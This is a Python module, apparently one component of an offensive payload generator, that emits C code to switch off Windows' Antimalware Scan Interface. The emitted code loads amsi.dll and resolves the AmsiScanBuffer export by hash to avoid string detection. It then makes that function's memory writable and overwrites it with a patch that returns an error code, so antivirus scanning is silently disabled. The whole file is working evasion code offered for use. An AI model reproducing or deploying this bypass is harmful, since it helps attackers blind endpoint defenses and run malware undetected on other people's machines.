class _amsi_bypass:
    def __init__(self):
        self.name = "amsi-bypass"
        self.desc = "AMSI Bypass with direct AmsiScanBuffer patch"

    def gen_header(self):
        return "int _patch_amsi(void);\nvoid _cleanup_amsi(void);"

    def gen_helpers(self):
        return """
static void* _get_amsi_module(void) {
    void* h = GetModuleHandleA("amsi.dll");
    if (!h) {
        h = LoadLibraryA("amsi.dll");
        if (!h) return 0;
    }
    return h;
}
"""

    def gen_code(self, hash_target=None):
        return """
int _patch_amsi(void) {
    void* amsi_base = _get_amsi_module();
    if (!amsi_base) return 0;

    void* target = _resolve_export(amsi_base, 0x29FCD18EU);
    if (!target) return 0;

    unsigned char patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    DWORD old;
    if (!VirtualProtect(target, sizeof(patch), PAGE_EXECUTE_READWRITE, &old)) return 0;
    memcpy(target, patch, sizeof(patch));
    VirtualProtect(target, sizeof(patch), old, &old);

    return 1;
}

void _cleanup_amsi(void) {
}
"""
